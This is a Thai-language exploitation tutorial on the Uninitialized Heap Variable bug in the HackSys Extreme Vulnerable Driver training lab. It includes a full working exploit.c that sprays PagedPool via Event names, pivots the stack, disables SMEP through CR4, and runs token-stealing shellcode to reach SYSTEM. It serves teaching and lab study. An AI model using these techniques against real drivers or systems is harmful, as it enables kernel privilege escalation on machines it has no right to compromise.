---
title: "HEVD: Uninitialized Heap Variable"
order: 60
draft: true
description: ของที่ค้างอยู่ไม่ได้มีแค่บน stack ใน Pool ก็มี และ รอบนี้เราจะทิ้งของไว้ด้วยการตั้งชื่อ
credit:
  title: HackSys Extreme Vulnerable Driver
  url: https://github.com/hacksysteam/HackSysExtremeVulnerableDriver
  author: HackSys Team
cover: /images/pwnbook/windows/kernel-stack-based/hevd-uninitialized-heap-variable/cover.png
downloads:
  - name: win-hevd-uninitialized-heap.zip
    url: /downloads/pwnbook/windows/win-hevd-uninitialized-heap.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

> โจทย์ในบทนี้มาจาก [HackSys Extreme Vulnerable Driver (HEVD)](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver) ของ [HackSys Team](https://hacksys.io/) ครับ

# บทนำ

บทที่แล้วเราเจอตัวแปรบน stack ที่ไม่ได้ initialize บทนี้เป็นเรื่องเดียวกันครับ แต่ย้ายไปอยู่ใน `Pool`

จากบท [Introduction to Kernel Pool](/pwnbook/windows/kernel-fundamental/introduction-to-kernel-pool/) เราเห็นกันไปแล้วว่า

- `ExAllocatePoolWithTag` **ไม่ได้ล้าง** memory ก่อนส่งให้ (เหมือน `malloc`)
- `ExFreePoolWithTag` **ไม่ได้ล้าง** ข้อมูลตอนคืน

เพราะฉะนั้นแล้ว chunk ที่เพิ่งขอมาใหม่ ก็มีข้อมูลของ **เจ้าของคนก่อน** ค้างอยู่ครับ ถ้า `Driver` ขอ memory มาแล้วใช้เลยโดยไม่ได้ตั้งค่าเอง มันก็กำลังใช้ข้อมูลของคนอื่นอยู่

มันคือ `Use After Free` กลับด้านนั่นเองครับ

| | Use After Free | Uninitialized Heap Variable |
|:---|:---|:---|
| ลำดับ | `Driver` free → **เรา** มาทับ → `Driver` ใช้ | **เรา** เขียน → เรา free → `Driver` ขอ แล้วใช้เลย |
| pointer ที่ค้าง | มี | ไม่มี |
| สิ่งที่ค้าง | pointer | ข้อมูล |

> [!IMPORTANT]
> บทนี้ใช้ `Stack Pivot` จากบท [Type Confusion](/pwnbook/windows/kernel-stack-based/hevd-type-confusion/) และ ความรู้เรื่อง `Pool` จากบท [Use After Free](/pwnbook/windows/kernel-stack-based/hevd-use-after-free/) ครับ

----
# ช่องโหว่

source อยู่ในไฟล์ [UninitializedMemoryPagedPool.c](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver/blob/master/Driver/HEVD/Windows/UninitializedMemoryPagedPool.c)

```c title="UninitializedMemoryPagedPool.h / UninitializedMemoryPagedPool.c (ตัดมาบางส่วน)" {4,14-18,22-26,29-34}
typedef struct _UNINITIALIZED_MEMORY_POOL
{
    ULONG_PTR Value;
    FunctionPointer Callback;
    ULONG_PTR Buffer[58];
} UNINITIALIZED_MEMORY_POOL;

NTSTATUS TriggerUninitializedMemoryPagedPool(_In_ PVOID UserBuffer)
{
    ULONG_PTR UserValue = 0;
    ULONG_PTR MagicValue = 0xBAD0B0B0;
    PUNINITIALIZED_MEMORY_POOL UninitializedMemory = NULL;

    UninitializedMemory = (PUNINITIALIZED_MEMORY_POOL)ExAllocatePoolWithTag(   // [1]
        PagedPool,
        sizeof(UNINITIALIZED_MEMORY_POOL),
        (ULONG)POOL_TAG
    );
    ...
    UserValue = *(PULONG_PTR)UserBuffer;

    if (UserValue == MagicValue) {                                              // [2]
        UninitializedMemory->Value = UserValue;
        UninitializedMemory->Callback = &UninitializedMemoryPagedPoolObjectCallback;
        ...
    }
    // version ที่ปลอดภัย: else { ExFreePoolWithTag(UninitializedMemory); UninitializedMemory = NULL; }

    if (UninitializedMemory)
    {
        ...
        UninitializedMemory->Callback();                                        // [3]
    }
}
```

- `[1]` ขอ memory จาก `PagedPool` ขนาด `0x1e0` bytes
- `[2]` ถ้าเราส่ง magic มา มันถึงจะตั้ง `Callback` ให้
- `[3]` ถ้าไม่ใช่ magic ก็เรียก `Callback` จากข้อมูลที่ค้างอยู่ใน chunk นั้นเลย และ รอบนี้ **ไม่เช็ค `NULL` ด้วย**

| | ค่า |
|:---|:---|
| `IOCTL` code | `0x222033` |
| `Pool` | `PagedPool` |
| ขนาด object | `0x1e0` (+ `_POOL_HEADER` `0x10` = chunk `0x1f0`) |
| `Callback` อยู่ที่ | `+0x08` ของ object |
| `Return Address` หลัง `call` | `HEVD + 0x87705` |

```asm title="WinDbg : uf HEVD!TriggerUninitializedMemoryPagedPool (ตัดมาบางส่วน)" {2-4,8-9}
    mov     r15d,1E0h
    mov     r8d,6B636148h                               ; tag 'Hack'
    mov     edx,r15d                                    ; ขนาด 0x1e0
    mov     ecx,esi                                     ; PoolType = 1 (PagedPool)
    call    qword ptr [HEVD!_imp_ExAllocatePoolWithTag]
    mov     qword ptr [rsp+48h],rax
    ...
    mov     rax,qword ptr [rsp+48h]
    call    qword ptr [rax+8]                           ; Callback
```

เพราะฉะนั้นแล้วโจทย์ของเราคือ **ทำให้ chunk ขนาด `0x1f0` ที่ว่างอยู่ใน `PagedPool` มี address ของเราอยู่ที่ offset `+0x08`** ก่อนที่ `HEVD` จะมาขอ

# ทิ้งของไว้ใน Pool

ในบท `Use After Free` `HEVD` ใจดีมี `IOCTL` ให้เราสร้าง object ปลอมได้เลย แต่บทนี้ไม่มีครับ แถมรอบนี้เป็น `PagedPool` ด้วย เราต้องหาทางเองว่า **มีอะไรบ้างใน Windows ที่เอาข้อมูลของเราไปเก็บใน `PagedPool`**

> 🤔 "ต้องเขียน Driver เองหรือเปล่า ?"

ไม่ต้องครับ แค่ **ตั้งชื่อ** ก็พอ

object ของ `Kernel` หลายอย่างตั้งชื่อได้ เช่น `Event`, `Mutex`, `Semaphore` (เพื่อให้ Process อื่นเปิดหาด้วยชื่อได้) และ ชื่อที่เราตั้งให้ `Kernel` ก็ต้องเก็บไว้ที่ไหนสักแห่ง ซึ่งก็คือใน `PagedPool` นั่นเองครับ

```c
HANDLE h = CreateEventW(NULL, FALSE, FALSE, L"ชื่ออะไรก็ได้ ยาวเท่าไหร่ก็ได้");
```

เพราะฉะนั้นแล้ว

- **เนื้อหา** ของ chunk = ชื่อที่เราตั้ง
- **ขนาด** ของ chunk = ความยาวของชื่อ
- **free** = `CloseHandle`

แค่ทฤษฎีเฉย ๆ อาจจะไม่เห็นภาพ เรามาดูของจริงกันดีกว่าครับ ผมสร้าง `Event` ที่ชื่อยาว `0x1e0` bytes พอดี (239 ตัวอักษร + `NULL` ตัวละ 2 bytes) ไป `0x800` ตัว ปิดไปครึ่งหนึ่ง แล้วดูจำนวน allocation ของ tag `ObNm` (Object Name) ก่อน และ หลัง

```text title="WinDbg : !poolused 2 ObNm" {2,5}
// ก่อน
 ObNm         0            0       1241        77712	object names , Binary: nt!ob
 
// หลัง (เหลือ Event 0x400 ตัวที่ยังไม่ได้ปิด)
 ObNm         0            0       2279       586848	object names , Binary: nt!ob
```

ใน `PagedPool` เพิ่มมา 509,136 bytes ครับ ถ้าหารด้วย `Event` 1,024 ตัวที่ยังเหลืออยู่ ได้ประมาณ 497 bytes ต่อตัว ซึ่งก็คือ chunk ขนาด `0x1f0` (496) ขนาดเดียวกับที่ `HEVD` จะขอ (ส่วนเกินนิดหน่อยมาจาก allocation เล็ก ๆ ตัวอื่นของระบบที่เพิ่มขึ้นในช่วงเดียวกัน)

## Object ปลอมที่เป็นชื่อ

ชื่อใน Windows เป็น `UTF-16` คือตัวอักษรละ 2 bytes เพราะฉะนั้นแล้ว address 8 bytes ก็คือ "ตัวอักษร" 4 ตัว

```stack title="ชื่อของ Event = UNINITIALIZED_MEMORY_POOL ปลอม"
+0x000 | "AAAA" | `Value` (ตัวอักษร 4 ตัว = 8 bytes)
! +0x008 | address ของ `mov esp, 0x440f41c1 ; ret` | `Callback` (ตัวอักษร 4 ตัว)
+0x010 | "AAAAAAAA"
* +0x020 | "0000000" ถึง "00007ff" | เลขกันชื่อซ้ำ
+0x02e | "AAAA ..." | เติมให้ครบ
+0x1de | NULL | จบชื่อ
```

> [!WARNING] ตัวอักษรต้องห้าม
> ในชื่อห้ามมีตัวอักษร `0x0000` (เพราะมันคือจบ string) และ ห้ามมี `\` (`0x005c` เพราะมันคือตัวคั่น path) ครับ \
> address ของ `Kernel` หน้าตาประมาณ `fffff805'4c0e8af0` ถ้าแบ่งเป็นก้อนละ 2 bytes ได้ `8af0`, `4c0e`, `f805`, `ffff` ไม่มีตัวไหนเป็น `0000` หรือ `005c` เลยใช้ได้ แต่ถ้า `KASLR` สุ่ม base มาแล้วบังเอิญมีก้อนไหนชน exploit ก็ต้องรอ reboot ครับ (ใน exploit มีเช็คไว้ให้)

ชื่อแต่ละตัวต้องไม่ซ้ำกันด้วยครับ ไม่อย่างนั้น `CreateEventW` จะเปิด `Event` ตัวเดิมให้แทนที่จะสร้างใหม่ ผมเลยใส่เลขไว้กลาง ๆ ชื่อ ซึ่งไม่ได้อยู่ทับ `Value` หรือ `Callback`

## Spray แล้วเจาะรู

```memory
id: uh-spray
title: PagedPool ขนาด 0x1f0
caption: ก่อนเริ่ม ใน `Pool` มี chunk ว่างที่มีข้อมูลของคนอื่นค้างอยู่ ถ้า `HEVD` ได้ chunk พวกนี้ไป `Callback` จะเป็นค่าอะไรก็ไม่รู้
[chunk]
chunk 1 | (ว่าง) ข้อมูลของคนอื่น #dim
chunk 2 | (ว่าง) ข้อมูลของคนอื่น #dim
chunk 3 | (ว่าง) ข้อมูลของคนอื่น #dim
chunk 4 | (ว่าง) ข้อมูลของคนอื่น #dim
--- สร้าง `Event` เยอะ ๆ ชื่อของมันไปเติม chunk ที่ว่างอยู่จนหมด (และ ขอ chunk ใหม่เพิ่มอีกเรื่อย ๆ)
chunk 1 = ชื่อของ Event 0 | Callback = pivot #gold
chunk 2 = ชื่อของ Event 1 | Callback = pivot #gold
chunk 3 = ชื่อของ Event 2 | Callback = pivot #gold
chunk 4 = ชื่อของ Event 3 | Callback = pivot #gold
--- `CloseHandle` ตัวเว้นตัว chunk กลับมาว่าง แต่ชื่อยังค้างอยู่ข้างใน
chunk 1 = (ว่าง) ชื่อของ Event 0 | Callback = pivot #green
chunk 3 = (ว่าง) ชื่อของ Event 2 | Callback = pivot #green
--- `HEVD` ขอ chunk ขนาดเดียวกัน ได้รูที่เราเจาะไว้ไปสักรู แล้วก็ `call` `Callback` ที่ค้างอยู่
chunk 3 = object ของ HEVD | Callback = pivot #red
```

> 🤔 "ทำไมไม่ปิดทุกตัวไปเลย ?"

ผมกลัวว่าถ้า chunk ในหน้า memory เดียวกันว่างหมด `Pool` จะคืนหน้านั้นให้ระบบไปเลยครับ แล้วตอน `HEVD` มาขอ อาจจะได้ memory หน้าใหม่ที่ไม่มีของเราอยู่ การเหลือตัวเว้นตัวไว้ทำให้ทุกหน้ายังมีคนใช้อยู่ (ข้อนี้ผมไม่ได้ทดลองเทียบนะครับ เป็นการกันไว้ก่อน)

# Exploit

ที่เหลือคือ `Stack Pivot` ชุดเดิม เปลี่ยนแค่ `Return Address` ที่ shellcode ไล่หาเป็น `HEVD + 0x87705`

```c title="exploit.c" collapse={26-47} {94-101,103-108,110,114-115}
// exploit.c : HEVD Uninitialized Heap Variable + Stack Pivot (Windows Server 2022 build 20348)
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <psapi.h>

#define IOCTL_UNINITIALIZED_HEAP 0x222033

#define PIVOT         0x2ccaf0          // mov esp, 0x440f41c1 ; ret
#define FAKE_STACK    0x440f41c1
#define POP_RCX_RET   0x21e64d          // pop rcx ; ret
#define MOV_CR4_RCX   0x3b0c37          // mov cr4, rcx ; ret
#define CR4_SMEP_OFF  0x2506f8
#define CR4_ORIGINAL  0x3506f8
#define HEVD_RETURN   0x87705           // HEVD!TriggerUninitializedMemoryPagedPool+0x199

#define OBJECT_SIZE   0x1e0             // sizeof(UNINITIALIZED_MEMORY_POOL)
#define NAME_CHARS    (OBJECT_SIZE / 2 - 1)                 // ชื่อ + NULL = 0x1e0 bytes พอดี
#define SPRAY_COUNT   0x800

typedef unsigned long long u64;

HANDLE events[SPRAY_COUNT];

unsigned char shellcode[] = {
    0x65, 0x48, 0x8b, 0x04, 0x25, 0x88, 0x01, 0x00, 0x00,   // mov rax, gs:[0x188]      ; _KTHREAD
    0x48, 0x89, 0xc2,                                       // mov rdx, rax
    0x48, 0x8b, 0x80, 0xb8, 0x00, 0x00, 0x00,               // mov rax, [rax+0xb8]      ; _EPROCESS ของเรา
    0x49, 0x89, 0xc0,                                       // mov r8, rax
    0x48, 0x8b, 0x80, 0x48, 0x04, 0x00, 0x00,               // mov rax, [rax+0x448]     ; ActiveProcessLinks
    0x48, 0x2d, 0x48, 0x04, 0x00, 0x00,                     // sub rax, 0x448
    0x48, 0x83, 0xb8, 0x40, 0x04, 0x00, 0x00, 0x04,         // cmp qword [rax+0x440], 4 ; PID 4 ?
    0x75, 0xe9,                                             // jne -> วนต่อ
    0x48, 0x8b, 0x88, 0xb8, 0x04, 0x00, 0x00,               // mov rcx, [rax+0x4b8]     ; Token ของ System
    0x80, 0xe1, 0xf0,                                       // and cl, 0xf0
    0x49, 0x89, 0x88, 0xb8, 0x04, 0x00, 0x00,               // mov [r8+0x4b8], rcx      ; ใส่ให้ Process เรา
    0x48, 0x8b, 0x52, 0x28,                                 // mov rdx, [rdx+0x28]      ; --- หา stack เดิม ---
    0x48, 0xb9, 0, 0, 0, 0, 0, 0, 0, 0,                     // mov rcx, <Return Address ใน HEVD>
    0x48, 0x83, 0xea, 0x08,                                 // sub rdx, 8
    0x48, 0x39, 0x0a,                                       // cmp [rdx], rcx
    0x75, 0xf7,                                             // jne -> ไล่ลงไปเรื่อย ๆ
    0x48, 0x89, 0xd4,                                       // mov rsp, rdx             ; กลับมาใช้ stack ของ Kernel
    0x48, 0xb9, 0, 0, 0, 0, 0, 0, 0, 0,                     // mov rcx, <CR4 เดิม>
    0x48, 0xba, 0, 0, 0, 0, 0, 0, 0, 0,                     // mov rdx, <mov cr4, rcx ; ret>
    0xff, 0xe2                                              // jmp rdx
};

u64 driver_base(const char *name) {
    LPVOID drivers[1024];
    DWORD  needed;
    char   base_name[260];
    EnumDeviceDrivers(drivers, sizeof(drivers), &needed);
    for (DWORD i = 0; i < needed / sizeof(LPVOID); i++) {
        GetDeviceDriverBaseNameA(drivers[i], base_name, sizeof(base_name));
        if (!_stricmp(base_name, name)) return (u64)drivers[i];
    }
    return 0;
}

int main(int argc, char **argv) {
    DWORD ret;

    u64 nt   = driver_base("ntoskrnl.exe");
    u64 hevd = driver_base("HEVD.sys");
    printf("[+] nt base    = %llx\n", nt);
    printf("[+] HEVD base  = %llx\n", hevd);

    // [1] shellcode
    char *sc = VirtualAlloc(NULL, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    *(u64 *)(shellcode + 0x44) = hevd + HEVD_RETURN;
    *(u64 *)(shellcode + 0x5a) = CR4_ORIGINAL;
    *(u64 *)(shellcode + 0x64) = nt + MOV_CR4_RCX;
    memcpy(sc, shellcode, sizeof(shellcode));

    // [2] stack ปลอม ตรง address ที่ gadget บังคับไว้
    char *page = VirtualAlloc((LPVOID)0x440f0000, 0x10000, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!page) { puts("[-] cannot map fake stack"); return 1; }
    memset(page, 0, 0x10000);
    VirtualLock(page, 0x10000);                             // ห้ามโดน page out
    printf("[+] fake stack = %x\n", FAKE_STACK);

    u64 *rop = (u64 *)FAKE_STACK;
    rop[0] = nt + POP_RCX_RET;
    rop[1] = CR4_SMEP_OFF;
    rop[2] = nt + MOV_CR4_RCX;
    rop[3] = (u64)sc;

    HANDLE h = CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver",
                           GENERIC_READ | GENERIC_WRITE, 0, NULL,
                           OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) { puts("[-] open failed"); return 1; }

    // [3] ชื่อของ Event = object ปลอม (ชื่อเป็น UTF-16 ตัวละ 2 bytes)
    wchar_t name[NAME_CHARS + 1];
    u64 pivot = nt + PIVOT;
    for (int i = 0; i < NAME_CHARS; i++) name[i] = L'A';    // +0x00 Value และ ที่เหลือ
    memcpy(&name[4], &pivot, 8);                            // +0x08 Callback
    name[NAME_CHARS] = 0;
    for (int i = 4; i < 8; i++)
        if (name[i] == 0 || name[i] == L'\\') { puts("[-] address has a bad char, reboot and retry"); return 1; }

    // [4] spray : ชื่อต้องไม่ซ้ำกัน เลยใส่เลขไว้ท้าย ๆ
    for (int i = 0; i < SPRAY_COUNT; i++) {
        swprintf(&name[16], 8, L"%07x", i);
        name[23] = L'A';
        events[i] = CreateEventW(NULL, FALSE, FALSE, name);
    }
    // [5] ปล่อยคืนครึ่งหนึ่ง ข้อมูลของเรายังค้างอยู่ใน chunk ที่ว่าง
    for (int i = 0; i < SPRAY_COUNT; i += 2) CloseHandle(events[i]);
    puts("[+] pool sprayed");

    // [6] ให้ HEVD ขอ memory โดยไม่ initialize
    u64 not_magic = 0x1337;
    DeviceIoControl(h, IOCTL_UNINITIALIZED_HEAP, &not_magic, sizeof(not_magic), NULL, 0, &ret, NULL);

    puts("[+] back in user mode");
    system(argc > 1 ? argv[1] : "cmd.exe");
    return 0;
}
```

- `[3]` สร้างชื่อ ใส่ address ของ gadget pivot ไว้ที่ตัวอักษรตัวที่ 4 - 7 (offset `+0x08`) แล้วเช็คตัวอักษรต้องห้าม
- `[4]` สร้าง `Event` `0x800` ตัว ชื่อไม่ซ้ำกัน
- `[5]` ปิดตัวเว้นตัว
- `[6]` ส่งค่าที่ไม่ใช่ magic ให้ `HEVD`

![system](/images/pwnbook/windows/kernel-stack-based/hevd-uninitialized-heap-variable/uh-system.png "ชื่อของ Event กลายเป็น function pointer ของ Kernel")

`nt authority\system` ครับ ^^ ผมรันไป 8 รอบ ได้ทุกรอบ

> [!CAUTION] บทนี้ลองผิดไม่ได้
> ในบท `Use After Free` ถ้า spray ไม่โดน `Callback` ก็ยังเป็นของเดิม ไม่มีอะไรพัง แต่บทนี้ถ้า `HEVD` ได้ chunk ที่ไม่ใช่ของเรา มันจะ `call` ไปตามข้อมูลของใครก็ไม่รู้ (หรือ `call 0` ถ้าเป็น memory ที่ยังไม่เคยมีใครใช้) แล้วจอฟ้าทันทีครับ \
> 8 รอบของผมไม่เจอเลย แต่เราไม่ได้เป็นคนเลือกว่า `Pool` จะส่ง chunk ไหนให้ `HEVD` เพราะฉะนั้นแล้วมันไม่ใช่ 100% แน่นอน ยิ่ง spray เยอะ โอกาสที่รูว่างทั้งหมดจะเป็นของเราก็ยิ่งสูง

> [!NOTE]
> object ที่ `HEVD` ขอมาในบทนี้ไม่ถูก free เลยนะครับ หลังรัน exploit ไป 5 รอบ `!poolused 2 Hack` บอกว่ามี allocation ใน `PagedPool` ค้างอยู่ 5 ก้อน (2,480 bytes) และ มันจะอยู่อย่างนั้นจนกว่าจะ reboot

# แล้วบัคที่เหลือของ HEVD ล่ะ ?

`HEVD` ยังมีบัคอีกหลายตัวที่เราไม่ได้ทำกันครับ ผมสรุปไว้ให้ว่าแต่ละตัวเป็นยังไงบน Lab ของเรา (`HEVD 3.00` x64 บน build `20348`)

| บัค | สถานะ |
|:---|:---|
| `NULL Pointer Dereference` | ใช้ไม่ได้แล้ว ท่านี้ต้องจอง memory ที่ address `0` ซึ่ง Windows ไม่อนุญาตมาตั้งแต่ Windows 8 (เหตุผลเดียวกับ `call 0x80` ในบทที่แล้ว) |
| `Integer Overflow` | ใช้ไม่ได้บน x64 ใน `HEVD 3.00` ตัวแปร `Size` เป็น 64 bit (`lea rax,[r14+4]` แล้ว `cmp rax,r15`) แต่ขนาดที่ส่งผ่าน `DeviceIoControl` ได้มากสุดแค่ 32 bit บวก 4 ยังไงก็ไม่ล้น บัคนี้ออกแบบมาสำหรับ x86 |
| `Pool Overflow` | ผมยังไม่ได้ลองครับ ท่านี้ต้องจัดเรียง `Pool` ให้ object เหยื่อมาอยู่ติดกับ buffer และ บน `Segment Heap` chunk แต่ละก้อนมี header ที่ถูกเช็คตอน free ด้วย เป็นเรื่องยาวพอจะแยกเป็นอีกบทได้เลย |
| `Memory Disclosure`, `Write NULL`, `Insecure Kernel File Access` | ยังไม่ได้เขียนครับ |

# สรุป

| | Uninitialized Stack Variable | Uninitialized Heap Variable |
|:---|:---|:---|
| ของที่ค้างอยู่ที่ | `Kernel` stack ของ thread เรา | chunk ที่ว่างอยู่ใน `Pool` |
| วิธีทิ้งของไว้ | `NtMapUserPhysicalPages` | ตั้งชื่อ `Event` แล้ว `CloseHandle` |
| ใครมาทับได้ | function ที่ถูกเรียกก่อนถึงบัค | ใครก็ตามที่ขอ chunk ขนาดเดียวกันไปก่อน |
| ถ้าพลาด | จอฟ้า | จอฟ้า |

- `ExAllocatePoolWithTag` ไม่ได้ล้าง memory ข้อมูลของเจ้าของคนก่อนยังอยู่
- เราเอาข้อมูลไปวางใน `PagedPool` ได้โดยไม่ต้องมีบัคอะไรเลย แค่ตั้งชื่อ object ของ `Kernel`
- วิธีแก้ที่ถูกต้องฝั่งคนเขียน `Driver` คือ ล้าง memory เองทุกครั้ง หรือ ใช้ `ExAllocatePool2` ที่ล้างให้อัตโนมัติ

ไฟล์ทั้งหมดอยู่ใน `win-hevd-uninitialized-heap.zip` ด้านบนนะครับ
